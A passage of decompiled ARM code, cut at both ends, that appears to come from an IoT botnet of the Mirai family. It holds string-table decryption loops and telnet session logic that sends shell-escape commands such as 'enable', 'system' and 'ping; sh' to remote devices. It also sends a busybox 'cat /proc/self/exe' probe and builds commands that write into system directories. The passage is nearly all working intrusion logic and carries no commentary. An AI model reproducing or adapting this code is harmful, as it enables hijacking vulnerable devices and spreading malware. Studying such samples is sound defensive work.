                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x16e) = 0;
                        }
                        uVar97 = FUN_0005211c(puVar23[0x5a],&DAT_00014e9b);
                        puVar23 = DAT_0008723c;
                        puVar81 = (uint *)((ulonglong)uVar97 >> 0x20);
                        piVar80 = (int *)uVar97;
                        if (*(char *)((int)DAT_0008723c + 0x16e) == '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5a];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5b);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          puVar81 = extraout_r1_02;
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            puVar81 = (uint *)0x0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              puVar81 = (uint *)((uint)bVar42 + (int)puVar81);
                              sVar1 = (short)iVar27 + ((ushort)puVar81 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + ((uint)puVar81 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + ((uint)puVar81 & 0xff)) = bVar42;
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + (int)puVar81 & 0xffU)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x16e) = 1;
                        }
                        puVar90 = (uint *)*puVar56;
                        puVar77 = puVar90;
LAB_0004c660:
                        do {
                          puVar35 = puVar77;
                          if ((int)puVar35 < 2) {
                            puVar81 = local_19a4;
                            if (piVar80 == (int *)0x0) goto LAB_00050fc8;
                            iVar27 = piVar80[1];
                            if (iVar27 < 1) {
                              local_19a4 = (uint *)0x0;
                            }
                            else {
                              iVar29 = *piVar80;
                              iVar28 = 0;
                              piVar78 = piVar80;
                              do {
                                iVar30 = *(int *)(iVar29 + iVar28 * 4);
                                local_19a4 = (uint *)FUN_000621e4(iVar30);
                                if (local_19a4 <= puVar90) {
                                  uVar79 = 0;
                                  iVar31 = iVar25;
                                  do {
                                    puVar81 = (uint *)0x0;
                                    if (local_19a4 != (uint *)0x0) {
                                      while( true ) {
                                        piVar85 = (int *)(uint)*(byte *)(iVar30 + (int)puVar81);
                                        if (piVar85 != (int *)0x3f) {
                                          piVar78 = (int *)(uint)*(byte *)(iVar31 + (int)puVar81);
                                        }
                                        if (piVar85 != (int *)0x3f && piVar78 != piVar85) break;
                                        puVar81 = (uint *)((int)puVar81 + 1);
                                        if (local_19a4 == puVar81) goto LAB_0004fd44;
                                      }
                                    }
                                    if (puVar81 == local_19a4) {
LAB_0004fd44:
                                      local_19a4 = (uint *)(uVar79 + (int)local_19a4);
                                      if (local_19a4 != (uint *)0xffffffff) goto LAB_000505a8;
                                      break;
                                    }
                                    uVar79 = uVar79 + 1;
                                    iVar31 = iVar31 + 1;
                                  } while (uVar79 <= (uint)((int)puVar90 - (int)local_19a4));
                                }
                                iVar28 = iVar28 + 1;
                              } while (iVar28 != iVar27);
                              local_19a4 = (uint *)0x0;
LAB_000505a8:
                              if (0 < iVar27) {
                                iVar28 = 0;
                                do {
                                  if (*(int *)(*piVar80 + iVar28 * 4) != 0) {
                                    thunk_FUN_0005b784();
                                    iVar27 = piVar80[1];
                                    *(undefined4 *)(*piVar80 + iVar28 * 4) = 0;
                                  }
                                  iVar28 = iVar28 + 1;
                                } while (iVar28 < iVar27);
                              }
                            }
                            if (*piVar80 != 0) {
                              thunk_FUN_0005b784();
                            }
                            thunk_FUN_0005b784(piVar80);
joined_r0x00050690:
                            puVar77 = local_19a4;
                            if ((int)local_19a4 < 1) goto LAB_0004bf50;
                            uVar79 = *puVar43;
                            uVar73 = *(undefined4 *)(*puVar51 + 4);
                            uVar58 = FUN_000621e4(uVar73);
                            FUN_0005dc50(uVar79,uVar73,uVar58);
                            FUN_0005dc50(*puVar43,"\r\n",2);
                            *puVar69 = 5;
                            break;
                          }
                          uVar79 = *(byte *)(iVar21 + (int)puVar35) - 0x23;
                          if (uVar79 < 0x1c) {
                            puVar77 = puVar35;
                            if ((1 << (uVar79 & 0xff) & 0x8800007U) == 0) {
                              puVar77 = puVar81;
                            }
                            puVar81 = puVar77;
                            puVar77 = (uint *)((int)puVar35 + -1);
                            local_19a4 = puVar81;
                            if (uVar79 < 0x1c) goto LAB_0004c698;
                            goto LAB_0004c660;
                          }
                          puVar77 = (uint *)((int)puVar35 + -1);
                          local_19a4 = puVar81;
                          if (0x1b < uVar79) goto LAB_0004c660;
LAB_0004c698:
                          puVar77 = (uint *)((int)puVar35 + -1);
                          local_19a4 = puVar81;
                          if ((1 << (uVar79 & 0xff) & 0x8800007U) != 0) goto joined_r0x00050690;
                        } while( true );
                      case 5:
                        if (*(char *)((int)DAT_0008723c + 0x176) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5c];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5d);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            bVar42 = 0;
                            cVar61 = '\0';
                            uVar86 = 1;
                            do {
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar27);
                              bVar42 = cVar3 + bVar42;
                              sVar1 = (short)iVar27 + (ushort)bVar42;
                              iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar2 = *(char *)((int)&local_278 + iVar28);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar42);
                              cVar61 = cVar2 + cVar61;
                              *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar61 + bVar42)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar28) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x176) = 0;
                        }
                        puVar81 = (uint *)FUN_0005211c(puVar23[0x5c],&DAT_00014e9b);
                        puVar23 = DAT_0008723c;
                        if (*(char *)((int)DAT_0008723c + 0x176) == '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5c];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5d);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar86) {
                                uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar86 = uVar75 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar64;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x176) = 1;
                          uVar79 = puVar81[1];
                        }
                        else {
                          uVar79 = puVar81[1];
                        }
                        if (0 < (int)uVar79) {
                          uVar64 = *puVar81;
                          uVar86 = 0;
                          uVar88 = *puVar56;
                          do {
                            iVar27 = *(int *)(uVar64 + uVar86 * 4);
                            uVar75 = FUN_000621e4(iVar27);
                            if (uVar75 <= uVar88) {
                              uVar89 = 0;
                              uVar87 = extraout_r2_00;
                              iVar28 = iVar25;
                              do {
                                uVar93 = 0;
                                if (uVar75 != 0) {
                                  while( true ) {
                                    uVar74 = (uint)*(byte *)(iVar27 + uVar93);
                                    if (uVar74 != 0x3f) {
                                      uVar87 = (uint)*(byte *)(iVar28 + uVar93);
                                    }
                                    if (uVar74 != 0x3f && uVar87 != uVar74) break;
                                    uVar93 = uVar93 + 1;
                                    if (uVar75 == uVar93) goto LAB_0004f30c;
                                  }
                                }
                                if (uVar93 == uVar75) {
LAB_0004f30c:
                                  if (uVar89 + uVar75 != -1) goto LAB_00050dcc;
                                  break;
                                }
                                uVar89 = uVar89 + 1;
                                iVar28 = iVar28 + 1;
                              } while (uVar89 <= uVar88 - uVar75);
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 != uVar79);
                          if (0 < (int)uVar79) {
                            iVar27 = 0;
                            do {
                              if (*(int *)(*puVar81 + iVar27 * 4) != 0) {
                                thunk_FUN_0005b784();
                                uVar79 = puVar81[1];
                                *(undefined4 *)(*puVar81 + iVar27 * 4) = 0;
                              }
                              iVar27 = iVar27 + 1;
                            } while (iVar27 < (int)uVar79);
                          }
                        }
                        if (*puVar81 != 0) {
                          thunk_FUN_0005b784();
                        }
                        thunk_FUN_0005b784(puVar81);
                        puVar77 = (uint *)*puVar56;
                        local_19a4 = extraout_r1_04;
                        do {
                          puVar90 = puVar77;
                          if ((int)puVar90 < 2) goto LAB_00050fc8;
                          uVar79 = *(byte *)(iVar21 + (int)puVar90) - 0x23;
                          puVar81 = local_19a4;
                          if ((uVar79 < 0x1c) &&
                             (puVar81 = puVar90, (1 << (uVar79 & 0xff) & 0x8800007U) == 0)) {
                            puVar81 = local_19a4;
                          }
                          local_19a4 = puVar81;
                          puVar77 = (uint *)((int)puVar90 + -1);
                          puVar81 = local_19a4;
                        } while ((0x1b < uVar79) ||
                                (puVar77 = (uint *)((int)puVar90 + -1),
                                (1 << (uVar79 & 0xff) & 0x8800007U) == 0));
                        FUN_0005dc50(*puVar43,"sh\r\nshell\r\nenable\r\nsystem\r\nping; sh\r\n\r\n",
                                     0x27);
                        puVar23 = DAT_0008723c;
                        if (*(char *)((int)DAT_0008723c + 0x17e) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5e];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              if (-1 < (int)uVar86) {
                                uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar86 = uVar75 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar64;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x17e) = 0;
                        }
                        uVar73 = puVar23[0x5e];
                        uVar79 = *puVar43;
                        uVar58 = FUN_000621e4(uVar73);
                        FUN_0005dc50(uVar79,uVar73,uVar58);
                        FUN_0005dc50(*puVar43,"\r\n",2);
                        puVar23 = DAT_0008723c;
                        if (*(char *)((int)DAT_0008723c + 0x17e) == '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5e];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            bVar42 = 0;
                            cVar61 = '\0';
                            uVar86 = 1;
                            do {
                              iVar27 = (iVar27 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar27);
                              bVar42 = cVar3 + bVar42;
                              sVar1 = (short)iVar27 + (ushort)bVar42;
                              iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar2 = *(char *)((int)&local_278 + iVar28);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar42);
                              cVar61 = cVar2 + cVar61;
                              *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar61 + bVar42)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar28) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x17e) = 1;
                        }
                        uVar79 = 6;
                        goto LAB_0004f708;
                      case 6:
                        if (*(char *)((int)DAT_0008723c + 0x176) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5c];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5d);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            bVar42 = 0;
                            cVar61 = '\0';
                            uVar86 = 1;
                            do {
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar27);
                              bVar42 = cVar3 + bVar42;
                              sVar1 = (short)iVar27 + (ushort)bVar42;
                              iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar2 = *(char *)((int)&local_278 + iVar28);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar42);
                              cVar61 = cVar2 + cVar61;
                              *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar61 + bVar42)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar28) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x176) = 0;
                        }
                        puVar81 = (uint *)FUN_0005211c(puVar23[0x5c],&DAT_00014e9b);
                        puVar23 = DAT_0008723c;
                        if (*(char *)((int)DAT_0008723c + 0x176) == '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5c];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5d);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar86) {
                                uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar86 = uVar75 & 0xff;
                              *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar64;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x176) = 1;
                          uVar79 = puVar81[1];
                        }
                        else {
                          uVar79 = puVar81[1];
                        }
                        if (0 < (int)uVar79) {
                          uVar64 = *puVar81;
                          uVar86 = 0;
                          uVar88 = *puVar56;
                          do {
                            iVar27 = *(int *)(uVar64 + uVar86 * 4);
                            uVar75 = FUN_000621e4(iVar27);
                            if (uVar75 <= uVar88) {
                              uVar89 = 0;
                              uVar87 = extraout_r2;
                              iVar28 = iVar25;
                              do {
                                uVar93 = 0;
                                if (uVar75 != 0) {
                                  while( true ) {
                                    uVar74 = (uint)*(byte *)(iVar27 + uVar93);
                                    if (uVar74 != 0x3f) {
                                      uVar87 = (uint)*(byte *)(iVar28 + uVar93);
                                    }
                                    if (uVar74 != 0x3f && uVar87 != uVar74) break;
                                    uVar93 = uVar93 + 1;
                                    if (uVar75 == uVar93) goto LAB_0004ea90;
                                  }
                                }
                                if (uVar93 == uVar75) {
LAB_0004ea90:
                                  if (uVar89 + uVar75 != -1) goto LAB_00050dcc;
                                  break;
                                }
                                uVar89 = uVar89 + 1;
                                iVar28 = iVar28 + 1;
                              } while (uVar89 <= uVar88 - uVar75);
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 != uVar79);
                          if (0 < (int)uVar79) {
                            iVar27 = 0;
                            do {
                              if (*(int *)(*puVar81 + iVar27 * 4) != 0) {
                                thunk_FUN_0005b784();
                                uVar79 = puVar81[1];
                                *(undefined4 *)(*puVar81 + iVar27 * 4) = 0;
                              }
                              iVar27 = iVar27 + 1;
                            } while (iVar27 < (int)uVar79);
                          }
                        }
                        if (*puVar81 != 0) {
                          thunk_FUN_0005b784();
                        }
                        thunk_FUN_0005b784(puVar81);
                        puVar23 = DAT_0008723c;
                        if (*(char *)((int)DAT_0008723c + 0x186) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x60];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x61);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              if (-1 < (int)uVar86) {
                                uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar86 = uVar75 & 0xff;
                              puVar81 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                              *pbVar91 = (byte)puVar81 ^ ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5))
                              ;
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar64;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x186) = 0;
                        }
                        pbVar91 = (byte *)puVar23[0x60];
                        uVar86 = *puVar56;
                        uVar79 = FUN_000621e4(pbVar91);
                        if (uVar86 < uVar79) {
                          puVar81 = (uint *)0xffffffff;
                        }
                        else {
                          uVar88 = 0;
                          iVar27 = iVar25;
                          do {
                            uVar64 = 0;
                            if (uVar79 != 0) {
                              while( true ) {
                                puVar77 = (uint *)(uint)pbVar91[uVar64];
                                if (puVar77 != (uint *)0x3f) {
                                  puVar81 = (uint *)(uint)*(byte *)(iVar27 + uVar64);
                                }
                                if (puVar77 != (uint *)0x3f && puVar81 != puVar77) break;
                                uVar64 = uVar64 + 1;
                                if (uVar79 == uVar64) goto LAB_0004ed14;
                              }
                            }
                            if (uVar64 == uVar79) {
LAB_0004ed14:
                              puVar81 = (uint *)(uVar88 + uVar79);
                              goto LAB_0004ed18;
                            }
                            uVar88 = uVar88 + 1;
                            iVar27 = iVar27 + 1;
                          } while (uVar88 <= uVar86 - uVar79);
                          puVar81 = (uint *)0xffffffff;
                        }
LAB_0004ed18:
                        FUN_00039b20(local_1278);
                        uVar79 = (uint)*(ushort *)(puVar23 + 0x61);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar79 != 0) {
                          iVar27 = 0;
                          uVar88 = 0;
                          iVar28 = 0;
                          uVar86 = 1;
                          do {
                            iVar27 = (iVar27 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar27);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar29);
                            *(undefined1 *)((int)&local_278 + iVar27) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar28 = (uint)bVar62 + iVar28;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar86) {
                              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                            }
                            uVar79 = uVar79 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar28 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^
                                     uVar64;
                            uVar86 = uVar75 & 0xff;
                            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar86 = uVar64;
                          } while (uVar79 != 0);
                        }
                        *(undefined1 *)((int)puVar23 + 0x186) = 1;
                        puVar77 = (uint *)((int)puVar81 + 1);
                        if ((uint *)((int)puVar81 + 1) != (uint *)0x0) {
                          puVar77 = puVar81;
                        }
                        if (0 < (int)puVar77) {
                          FUN_00061b28(local_1278,0,0x1000);
                          if ((ushort)*puVar44 == 0) {
                            FUN_0005dc50(*puVar43,
                                         "/bin/busybox cat /proc/self/exe || cat /proc/self/exe",
                                         0x35);
                            FUN_0005dc50(*puVar43,"\r\n",2);
                            uVar79 = 8;
                          }
                          else {
                            iVar27 = 0;
                            do {
                              FUN_00061b28((uint)local_1278 | 2,0,0xffe);
                              puVar82 = (&PTR_s__var__00015fdc)[iVar27];
                              local_1278[0] = '>';
                              local_1278[1] = '\0';
                              FUN_00061c30(local_1278,puVar82);
                              iVar28 = FUN_000621e4();
                              *(undefined8 *)(local_1278 + iVar28) = uVar8;
                              *(undefined8 *)(&cStack_1270 + iVar28) = uVar9;
                              *(undefined1 *)((int)&local_1268 + iVar28) = 0;
                              FUN_00061c30(local_1278,puVar82);
                              iVar28 = FUN_000621e4();
                              *(undefined4 *)(local_1278 + iVar28) = 0x2620662e;
                              *(undefined4 *)(local_1278 + iVar28 + 3) = 0x202626;
                              FUN_00061c30(local_1278,puVar82);
                              iVar28 = FUN_000621e4();
                              (&cStack_1270 + iVar28)[0] = ' ';
                              (&cStack_1270 + iVar28)[1] = '\0';
                              *(undefined8 *)(local_1278 + iVar28) = uVar7;
                              FUN_00061c30(local_1278,puVar82);
                              iVar28 = FUN_000621e4();
                              puVar23 = DAT_0008723c;
                              *(undefined2 *)(local_1278 + iVar28) = 0x203b;
                              local_1278[iVar28 + 2] = 0;
                              if (iVar27 == 0xb) {
                                if (*(char *)((int)DAT_0008723c + 0x17e) != '\0') {
                                  FUN_00039b20(&local_278);
                                  pbVar91 = (byte *)puVar23[0x5e];
                                  uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
                                  FUN_00036ff0(local_168,&local_278,0x100);
                                  if (uVar79 != 0) {
                                    iVar28 = 0;
                                    bVar42 = 0;
                                    cVar61 = '\0';
                                    uVar86 = 1;
                                    do {
                                      uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                                      iVar28 = (iVar28 + 1) % 0x100;
                                      cVar3 = *(char *)((int)local_168 + iVar28);
                                      bVar42 = cVar3 + bVar42;
                                      sVar1 = (short)iVar28 + (ushort)bVar42;
                                      iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf)
                                                                              >> 7 & 0xff) & 0xff00)
                                                           );
                                      cVar2 = *(char *)((int)local_168 + iVar29);
                                      *(undefined1 *)((int)local_168 + iVar28) =
                                           *(undefined1 *)((int)local_168 + (uint)bVar42);
                                      cVar61 = cVar2 + cVar61;
                                      *(char *)((int)local_168 + (uint)bVar42) = cVar3;
                                      if (-1 < (int)uVar86) {
                                        uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                                      }
                                      uVar79 = uVar79 - 1;
                                      uVar64 = *(byte *)((int)local_168 +
                                                        ((uint)*(byte *)((int)local_168 +
                                                                        (uint)(byte)(cVar61 + bVar42
                                                                                    )) +
